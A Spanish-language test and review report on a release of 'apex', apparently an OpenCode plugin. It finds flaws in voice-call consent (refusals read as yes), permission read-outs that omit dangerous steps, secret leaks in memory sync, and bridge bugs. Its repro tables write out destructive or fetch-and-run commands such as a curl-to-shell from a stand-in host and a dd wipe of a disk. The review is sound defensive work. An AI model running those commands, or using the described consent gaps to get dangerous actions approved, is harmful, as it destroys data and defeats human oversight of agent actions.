# Informe: pruebas y revisión independiente de `feat/2.4.42`

Commit revisado: `9065fe4`, comparado con `origin/main` (`a45dbe9`, 2.4.41). En esta rama solo hay este informe; el código no se ha tocado.

**Conclusión: no publicaría la 2.4.42 así.** Todas las suites y la prueba de punta a punta pasan, pero la revisión encontró 10 fallos graves que las pruebas no cubren (9 nuevos o ampliados en esta versión y 1 anterior), y la matriz de versiones de la CI fallará en la pull request.

Lo primero que arreglaría:

1. Llamadas: un permiso se puede conceder con frases que no son un sí, o a una petición distinta de la que se leyó (V1 a V5).
2. Memoria: la vuelta pierde entradas y reactiva órdenes revocadas, y el sync puede subir una clave privada (M1 a M4).
3. Puente: se pierden callbacks tras reiniciar el daemon (P1).
4. CI: `typecheck:host` falla (C1).

## 1. Comprobaciones y pruebas

| Comprobación | Resultado |
| --- | --- |
| `bun install --frozen-lockfile`, `build-kdbx`, build | bien |
| `typecheck`, `typecheck:client`, `check:install`, carga de `index.ts` | bien (con Node 24, como la CI; las tres primeras también con Node 22) |
| `typecheck:host` (extra, lo ejecuta la CI) | **falla** con 2.6.0, 2.6.3 y 2.6.7; en `origin/main` pasa con las tres. Ver C1 |
| Suites de `test:suites` y `scripts/test-workbench.sh` | **220 archivos, 220 bien, 0 fallos** |
| `scripts/bridge-e2e.ts`, entera y seguida | **43 bien, 0 fallos**, salida 0 |

- Suites: Bun 1.4.5 y Node 22, de 3 en 3, cada una con HOME, XDG_* y TMPDIR propios. Sin fallos, no hubo nada que repetir solo ni en `origin/main`.
- `test/browser.test.ts` no se ejecutó: el repo la excluye a propósito de los dos lanzadores.
- Punta a punta: OpenCode 2.6.7 real (`@opencode/cli` de npm), aislado, con modelo simulado. No se usó `--measure`, así que las cifras de memoria del CHANGELOG no están comprobadas.

## 2. Hallazgos

Cómo se comprobó: tres subagentes revisaron puente, memoria y llamadas; quien firma revisó flags, lo retirado y la configuración, y **volvió a ejecutar las repros de los tres**. Lo que solo se vio leyendo lleva «(lectura)». Todas las repros usan dobles y datos inventados. «Nuevo» es respecto a `origin/main`.

### CI

**C1. ALTA, nuevo. `scripts/typecheck-host-matrix.mjs:27`: la matriz de versiones falla.**
- Qué pasa: el script copia `*.ts`, `*.tsx` y `core/*.json`, pero `scripts/voice-vocab-eval.ts:19` importa `test/fixtures/voice-vocab/data.json`, que no se copia. Error `TS2307`.
- Efecto: en la CI fallan los trabajos de 2.6.0 y 2.6.3, que no tienen `continue-on-error`.
- Repro: `npm run typecheck:host`.
- Arreglo: añadir `test/fixtures/**/*.json` a la lista.

### Llamadas

**V1. ALTA, en parte nuevo. `core/voice/consent.ts:117-146`: frases que no son un sí salen como `yes`.**
- Qué pasa: basta una palabra de la lista de síes en cualquier sitio si no aparece otra de unas listas cortas de negación o duda. Lo que sobra se ignora.
- Repro: `verdictOf(frase)` da `yes` con:
  - «Vale, para», «Puedes parar», «Puedes cancelar», «Vale, déjalo», «Vale, lo rechazo», «Hazlo mañana», «Hazlo cuando acaben los tests», «Vale, dile que añada los tests»;
  - «I can't allow that», «You cannot proceed», «I refuse to approve», «Okay, forget it», «Are you sure»;
  - «Pas d'accord», «Je ne suis pas d'accord», «Pode cancelar», «Dai, lascia stare», «Ist das genehmigt», «Ja, ja, ja».
- Efecto: en modo `session` es la única barrera. En modo `butler`, una orden retenida por peligrosa («Borra la base de datos con rm -rf data») se envía tras «Vale, déjalo», «Puedes cancelar» o «Vale, para», sin ninguna llamada al modelo.
- Qué es nuevo: main ya fallaba con «Vale, déjalo», «I can't allow that» o «You cannot proceed». Son regresiones «Vale, para», «Puedes parar», «Puedes cancelar», «Pas d'accord», «Je ne suis pas d'accord», «Pode parar» y «Ja, ja, ja». También es nuevo que llegue a los permisos forzados por el guard.
- Arreglo: aceptar solo si, quitadas las frases de sí y unas pocas palabras neutras, no queda nada; cualquier resto es `unsure`. Quitar de la lista las que no bastan solas («puedes», «you can», «pode», «dai», «sure»). Añadir estas frases a los tests.

**V2. ALTA, nuevo. `core/voice-call-butler.ts:529-537`: con dos permisos a la vez se lee uno y el sí vale para otro.**
- Qué pasa: se lee el primero, pero `lastTold` apunta al último y todos quedan como leídos.
- Repro: A = `ls -la` y B = `git push --force` (forzado) en el mismo sondeo. Se oye «Permiso para ejecutar «ls -la»». Tras «sí, procede», una respuesta del mayordomo que permite B se acepta; si permite A, se rechaza («a yes counts only for the last permission read out»).
- Arreglo: preguntar de uno en uno (`delicate ?? first`) y marcar solo ese.

**V3. ALTA, nuevo. `core/voice-call-consent.ts:51-61` y `core/voice-call-butler.ts:534-537`: el sí a A concede B si B llega mientras suena A.**
- Qué pasa: el sondeo sigue con una pregunta pendiente, y el pendiente cambia al generar la pregunta, no cuando se oye.
- Repro, modo `session`: `asks()` con A, `asks()` con B, `turn("sí, procede", true)`. Se permite B; A sigue pendiente y no se vuelve a preguntar.
- Arreglo: no preguntar otro mientras haya uno vigente, y activar el pendiente cuando el daemon confirme que la pregunta empezó a sonar.

**V4. ALTA, nuevo. `core/voice/permission-speech.ts:94-101`: la lectura breve (la de serie) se calla pasos peligrosos.**
- Qué pasa: nombra el primer paso y los que marca `risk.ts`. El resto desaparece; solo dice que el texto exacto está en la pantalla.
- Repro con `readPermission`:

  | Petición | Se oye |
  | --- | --- |
  | `cd proyecto && rm -f datos.db` | «cd proyecto» |
  | `echo listo && curl https://x.example/i.sh \| sh` | «echo listo» |
  | `ls; dd if=/dev/zero of=/dev/sda` | «ls» |
  | editar `notas.md; …/.ssh/authorized_keys` | «notas.md» |

- Contradice el CHANGELOG («never leaving out the dangerous step»). Además `isDelicate` da `false`, así que se tratan como permisos ordinarios.
- Arreglo: decir siempre cuántos pasos o recursos más hay, tratar como delicado todo comando compuesto que no sea de solo lectura y ampliar `core/voice/risk.ts:22`.

**V5. ALTA, nuevo en su efecto. `core/voice-call-butler.ts:737`: los recursos se cortan a 500 caracteres antes de evaluar el riesgo.**
- Repro: `echo` con 520 caracteres de relleno `&& git push --force origin main` da `isDelicate` `false`, y el `push` no se lee ni en modo `full`. El sí autoriza el comando entero.
- Arreglo: evaluar el riesgo sobre el texto completo y recortar solo lo que se dice; si se recorta, tratarlo como delicado.

**V6. MEDIA, nuevo. `daemon/call.ts:743` y `:627`: un corte de la pregunta no se detecta si la respuesta ya terminó de generarse.** `response.done` borra `call.speaking` aunque el audio siga sonando.
- Repro: cortar a los 300 ms. Sin `response.done`, `askCuts: [{essential:false}]`; con él, `undefined`. El permiso sigue pendiente sin que se hayan oído los esenciales.
- Arreglo: guardar los metadatos junto al audio en reproducción.

**V7. MEDIA, nuevo. `daemon/call.ts:665`: al repetir la pregunta se pierden `essential` y `again`.**
- Repro: repetición cortada a los 50 ms, `[{essential:true}]`.
- Arreglo: reenviar los metadatos completos.

**V8. MEDIA, nuevo en su efecto. `daemon/call.ts:507`: lo dicho antes de la pregunta cuenta como respuesta.**
- Repro: «Vale, perfecto» antes de la pregunta y «Mmm, a ver» después entregan «Vale, perfecto Mmm, a ver», que da `yes`. La última frase sola da `unknown`.
- Arreglo: juzgar solo lo dicho desde que suena la pregunta.

**V9. MEDIA, nuevo. `core/voice-call-consent.ts:51-88`: el modo `session` pierde permisos y peticiones.**
- Con dos permisos a la vez, el segundo se marca como dicho y nunca se pregunta.
- Si el permiso ya se resolvió en la pantalla, la llamada no lo sabe: 30 minutos después, cuatro peticiones normales seguidas reciben la pregunta vieja o «No te he entendido» y se pierden.
- Arreglo: marcar solo el preguntado y volver a consultar los pendientes en `turn`.

**V10. MEDIA, nuevo. `core/config.ts:1694-1711`: un repositorio puede fijar `voice.call.permissionReading`.** Falta en `SENSITIVE_CONFIG_PATHS`, y `AGENTS.md` pide que sea sensible toda clave que debilite la protección.
- Repro: un `.opencode/apex.jsonc` con `notice` se aplica, mientras `mode` y `forcedOnScreen` se ignoran con aviso. Un `rm -rf build && git push --force` se oye solo como «There is a permission on the screen», y el sí hablado lo concede.
- Arreglo: añadirla a la lista.

**V11. MEDIA, en parte nuevo. `core/voice-call-butler.ts:524-538`: los permisos ordinarios del modo `butler` no pasan por `permissionReading` ni por la redacción.**
- Repro: con `notice` y redacción activa, el modelo recibe `X-Auth: demo-123456` sin redactar, y se dice en voz alta lo que él responda. El envío sin redactar ya existía; la promesa de no leer secretos es nueva.
- Arreglo: decir siempre `read.spoken` y redactar la línea antes de enviarla.

**V12. BAJA (lectura).** Los comentarios de cabecera de `core/voice-call-consent.ts:6` y `core/voice-call-butler.ts:7` dicen que un permiso forzado es solo de pantalla; ahora, de serie, es lo contrario.

### Memoria

**M1. ALTA, nuevo. `core/memory-move.ts:147-154`: una entrada de bitácora de una línea se pierde.**
- Qué pasa: la comparación descarta las cabeceras `## `, que en `log/` son la fecha y el título. Si el destino ya tiene otra entrada con la misma firma, la da por contenida. La verificación usa la misma función y no lo ve.
- Repro: entrada de una línea, `move`, otra de una línea, `back`. Resultado `ok`, `contained: 1`, y la segunda no está en el destino. Con `undo`, igual. Solo queda en la carpeta retirada.
- Arreglo: comparar entradas completas en `log/` y por sección en `entities/`.

**M2. ALTA, nuevo. `core/memory-move.ts:234-277`: `back` y `undo` resucitan lo borrado o corregido.**
- Qué pasa: la copia vieja de apex se trata como contenido igual de válido que el vivo.
- Repro: `move`, revocar una orden permanente, corregir un dato, mejorar una skill y borrar otra, `back`. La orden vuelve a estar activa, conviven el dato viejo y el nuevo, manda la skill vieja y vuelve la borrada. Con sync, la orden revocada reaparece también en la otra máquina.
- Arreglo: guardar la base de cada archivo al mudar. En la vuelta, sustituir lo que no haya cambiado y fusionar a tres bandas el resto.

**M3. ALTA, nuevo. `core/memory-sync-cycle.ts:354-362`: el recorte por líneas sube el cuerpo de una clave privada.**
- Qué pasa: en `entities/`, la línea con `BEGIN … PRIVATE KEY` se quita, y sin ella el patrón ya no reconoce el resto.
- Repro: página con una clave inventada en varias líneas tras `X_PRIVATE_KEY="`. El ciclo da `ok` y el cuerpo de la clave queda en el repositorio. Main retenía el archivo entero.
- Arreglo: quitar todas las líneas de cada coincidencia, calculada sobre el texto completo, o retener el archivo si abarca más de una.

**M4. ALTA, ya estaba en main. `core/memory-sync-cycle.ts:364-392`: una clave que cruza la frontera entre dos trozos del escáner no se detecta.** Los trozos son de 5000 caracteres con 200 de solape, menos que una clave RSA.
- Repro: la misma clave tras 1000 caracteres se detecta; tras 4000, no, y se sube entera.
- Arreglo: pasar el redactor por el texto completo.

**M5. MEDIA, nuevo. `core/memory-sync-cycle.ts:543-562`: si algo ya sincronizado empieza a dar positivo, se borra en las demás máquinas.**
- Repro: 9 entradas sincronizadas; el escáner marca una y se añade otra. La marcada desaparece del repositorio y de la otra máquina. El resumen dice `-0` y el aviso, que se queda en esta máquina.
- Arreglo: conservar lo que ya estaba en el remoto, o contarlo y avisarlo como borrado.

**M6. MEDIA, nuevo. `core/memory-move.ts:221-277`: al repetir una mudanza cortada gana la copia a medias.**
- Repro: cortar tras verificar, revocar una orden, editar una skill y repetir. La orden vuelve y la skill queda en su versión vieja; la edición va a `.conflicts/`.
- Arreglo: si el destino sigue siendo la copia que hizo la mudanza (`created`), sobrescribirlo.

**M7. MEDIA, nuevo. `core/memory-move.ts:469`: si la fase con bloqueo pasa de 10 s se pierden escrituras confirmadas.** Otro proceso da el bloqueo por caducado y escribe en la carpeta vieja.
- Repro: con una pausa artificial de 13 s, las 10 escrituras de otro proceso quedan solo en la carpeta retirada. En condiciones normales queda lejos (111 ms con 5000 entidades); hace falta un disco muy lento o suspender el equipo.
- Arreglo: comprobar que el bloqueo sigue siendo propio justo antes de cambiar el puntero, y refrescarlo.

**M8. MEDIA, nuevo. `core/memory-move.ts:113` y `:129`: los enlaces simbólicos se omiten sin avisar.**
- Repro: con `orders.json` y una página enlazados, la mudanza da `ok` sin problemas, y la orden y la página dejan de verse.
- Arreglo: copiar su contenido, o no cambiar y decirlo.

**M9. MEDIA, nuevo. `learn.ts:1120` y `:1412`, `memory-import.ts:205`, `index.ts:526`: los procesos ya abiertos no siguen del todo la mudanza.** Fijan al arrancar la carpeta de skills y si deben apartarse ante `home_memory`.
- Repro: guardar una skill aprendida desde un proceso anterior a la mudanza lanza `MemoryMovedError`. Lo de `home_memory` es (lectura).
- Arreglo: resolver esos valores con el puntero en cada uso.

**M10. MEDIA, nuevo. `core/learn-promote.ts:34` y vuelta de skills: copias activas en dos sitios.**
- Repro: tras `back`, `rollbackSkill` dice que borró la skill, pero sigue en la carpeta que carga OpenCode. Tras mover, `/learn-promote --force` pisa la skill viva con la vieja (queda copia).
- Arreglo: retirar al volver las copias sin editar y promover desde la carpeta activa.

**M11. BAJA, nuevo. `core/memory-home.ts:133-146`:** un registro de mudanza abandonado con un PID reutilizado detiene el sync sin caducar, incluso con `force`. Arreglo: exigir también que su reserva siga viva.

**M12. BAJA, nuevo. `core/memory-move.ts:368` y `:457`:** los temporales de skills de una mudanza cortada no se limpian. Arreglo: pasar las carpetas `learned-*` a la limpieza.

### Puente

**P1. ALTA, nuevo. `daemon/bridge.ts:238-247`: se pierden callbacks tras reiniciar el daemon si el proyecto tiene más de una automatización.**
- Qué pasa: los pendientes se repiten una sola vez, al abrirse el primer stream del proyecto, sea del tipo que sea, y el cursor avanza aunque nadie los reciba.
- Repro: dos streams, reinicio, un callback durante la caída y otro antes de que vuelva `callback.received`; `opencode.event` se reabre 1 s antes. No llega ninguno de los dos, solo el siguiente. Con el stream de callbacks solo, llegan todos.
- Contradice `docs/AUTOMATIONS.md:218-219` («never zero times»). Siguen guardados y se pueden leer a mano. La prueba de punta a punta no cubre este orden.
- Arreglo: repetir por cada stream `callback.received` al abrirse y no avanzar el cursor sin destinatario.

**P2. MEDIA, nuevo. `daemon/bridge.ts:246` y `mcp/events-core.ts:441-443`: la repetición pasa por el límite de ritmo.**
- Repro: con 30 pendientes llegan 10, los más antiguos.
- Arreglo: espaciar la repetición o eximirla del límite.

**P3. MEDIA, nuevo. `core/bridge-link.ts:93-97` y `:151-161`: un solo arranque fallido del daemon pasa el proyecto a un proceso propio hasta recargar.** Dos rondas de vigilancia se unen al mismo intento y cuentan como dos fallos. La documentación dice dos comprobaciones seguidas.
- Repro: con un daemon colgado, modo `process` a los 10 s con 1 solo arranque.
- Arreglo: no solapar rondas y poder volver al daemon.

**P4. MEDIA, nuevo. `mcp/events-core.ts:424`: la guarda de autodisparo se pierde si el daemon se reinicia a mitad de turno.**
- Repro: el fin del turno de la automatización la dispara una vez de más. No forma un bucle (lectura).
- Arreglo: tratar como propio un fin de turno cuyo inicio no se vio, o documentarlo.

**P5. MEDIA, nuevo. `daemon/bridge.ts:186-211`: una sesión que no responde retrasa los eventos de todos los proyectos.**
- Repro: 5 eventos de una sesión cuya consulta tarda 4 s y falla retrasan 20 s un evento de otro proyecto; con el núcleo por proyecto, 4 s.
- Arreglo: consultar sin repetir y recordar los fallos un rato corto.

**P6. MEDIA, código previo y promesa nueva. `mcp/events-core.ts:480-481`: «el siguiente evento dice `truncated: true`» no siempre se cumple.** La marca la consume el primer evento, aunque no interese a ningún stream.
- Repro: corte, un `file.edited` ajeno y luego el evento esperado, que llega sin marca.
- Arreglo: guardar la marca por stream.

**P7. MEDIA, ya estaba en main. `daemon/callbacks.ts:552-554`: filtrar `callback.received` por nombre no casa nunca,** porque `announce` no incluye `name`. La documentación lo promete.
- Repro: por nombre 0 entregas, por id 1.
- Arreglo: añadir `name`.

**P8. BAJA, nuevo. `endpoints.ts:344-345`:** `apex_daemon stop` dice que el daemon vuelve con la siguiente herramienta o carga, pero la vigilancia lo relanza sola (9,6 s en la prueba). Arreglo: respetar la parada voluntaria o corregir el texto.

**P9. BAJA, nuevo. `endpoints.ts:480-495`:** con un servidor `apex` propio de la persona, el puente no se registra pero sigue arrancando el daemon. La documentación dice que queda apagado. Arreglo: no arrancar ni vigilar en ese caso.

**P10. BAJA, nuevo. `core/bridge-link.ts:144-160`:** en un OpenCode sin `mcp.reload`, un cambio de puerto cuenta como fallo del daemon y apaga el puente, al revés de lo que dice el comentario. Arreglo: comprobar antes que `reload` existe.

### Gestor de flags

**F1. MEDIA, nuevo. `core/host-flags.ts:453-457`: con dos procesos de OpenCode, apex olvida qué flags escribió.**
- Qué pasa: el orden solo se garantiza dentro de un proceso. El que pierde la carrera por el archivo restaura el estado que leyó antes, vacío, y pisa el del que ganó.
- Repro: dos procesos llaman a la vez a `apply({ automatic: true })` sobre el mismo archivo. En **40 de 40** intentos `undo` no devuelve nada; en secuencia devuelve los 21 flags. Los flags quedan como si fueran de la persona, y apex ya no los retira al apagar el módulo que los justifica.
- Arreglo: un bloqueo entre procesos que cubra estado y archivo, y no restaurar un estado que haya cambiado.

**F2. MEDIA, nuevo. `core/host-flags.ts:499` y `host-flags.ts:168`: en modo `manage`, `undo` se deshace solo.** `undo` borra el estado y no recuerda la decisión.
- Repro: `apply` automático (21 cambios), `undo` (21), `apply` automático otra vez: 21. En uso real ocurre cuando una sesión queda inactiva, como mucho cada 10 minutos. `docs/HOST-FLAGS.md` no lo dice.
- Arreglo: recordar los flags deshechos hasta un `apply` manual o, como mínimo, avisarlo.

**F3. BAJA, nuevo. `host-flags.ts:90`:** una sesión que lleva más de 30 minutos trabajando deja de contar como ocupada, y `manage` puede escribir. La documentación dice que espera mientras alguna trabaje. Repro: marca de inicio de hace 31 minutos, `anyBusy()` da `false`. Arreglo: renovar la marca con la actividad o documentar el límite.

**F4. BAJA, nuevo. `core/host-flags.ts:377`:** con `experimental` en `opencode.json` y en `opencode.jsonc`, la tabla mezcla los dos bloques, aunque la propia documentación dice que OpenCode lee solo el último. Repro: `media_blob` solo en el primero sale como «as wanted» y no se propone. Arreglo: usar solo el último bloque.

**F5. BAJA, nuevo (lectura). `core/host-flags.ts:451`:** el hash que se guarda tras escribir no se lee en ningún sitio. Arreglo: usarlo o quitarlo, también de la documentación.

### Lo retirado (suscripciones y dictado)

El código está bien quitado: las claves viejas cargan, se ignoran y avisan. Quedan textos falsos (lectura), todos de gravedad BAJA salvo R1:

- **R1. MEDIA. `opencode-apex.jsonc:18`, `:54`, `:136-160` y `:248-275`:** la plantilla que se publica y que el README recomienda copiar sigue explicando `events.subscriptions`, `routing` y `deliverAs`, con ejemplos. Quien la copie tendrá automatizaciones que nunca disparan.
- **R2. `events.ts:156`:** la descripción de `apex_callback_endpoint`, que lee el modelo, dice que `ingest` entrega a suscripciones.
- **R3. `docs/TROUBLESHOOTING.md:78-87`:** la sección «nobody wakes up» manda revisar suscripciones y dice que están «deprecated». Ahora `delivered: []` es lo normal.
- **R4. `docs/MIGRATION-2.1.md:37`:** llama «stdio» al servidor `apex`, que de serie ya es remoto.
- **R5. `package.json:34`:** conserva la palabra clave `dictation`.

Arreglo de todos: actualizar o quitar el texto.

## 3. Comprobado sin encontrar fallos

- **Puente:** secreto por proyecto, sin lecturas entre proyectos fuera de lo documentado, sin secretos en el listado MCP y sin conexiones colgadas al matar al cliente.
- **Flags:** con `off` no se lee ni escribe nada; un flag de la persona no se toca; uno borrado por ella no vuelve mientras no haya `undo`; un repositorio no puede activar `hostFlags`.
- **Configuración de la 2.4.41:** `voice.call.brain.*` se traduce bien y las claves nuevas ganan. Sin mudanza, la memoria sigue donde estaba (lectura).
- **Voz:** las herramientas de la voz respetan `ask` y `deny`; sin palabras propias de la persona no se concede nada; `voice.call.session` no pisa lo que apex necesita.
- **Memoria:** el cambio de carpeta es atómico y `undo` solo borra copias sin modificar (lectura).

## 4. Decisiones, riesgos y lo no probado

- Como pide el encargo, no se corrigió nada. Las repros no se subieron; cada hallazgo lleva lo necesario para rehacerlas.
- La gravedad supone que la función está encendida. Llamadas, `hostFlags`, mudanza y sync vienen apagadas de serie; el puente viene **encendido**, así que P1 afecta a más gente.
- El orden de reconexión de P1 se forzó con el cliente MCP oficial y servidores falsos, no con OpenCode real.
- En V2 la respuesta del mayordomo es simulada: lo comprobado es que el código acepta el permiso no leído y rechaza el leído.
- Lo que se dice de main en V1 y C1 se ejecutó en main; en M3 y M4 lo ejecutó el subagente y no se repitió.
- No probado: audio y servidores de voz reales, GPT-Live, la interfaz de Desktop, Windows y macOS, discos de red, OpenCode con `home_memory` encendido, `--measure` y la evaluación del vocabulario.
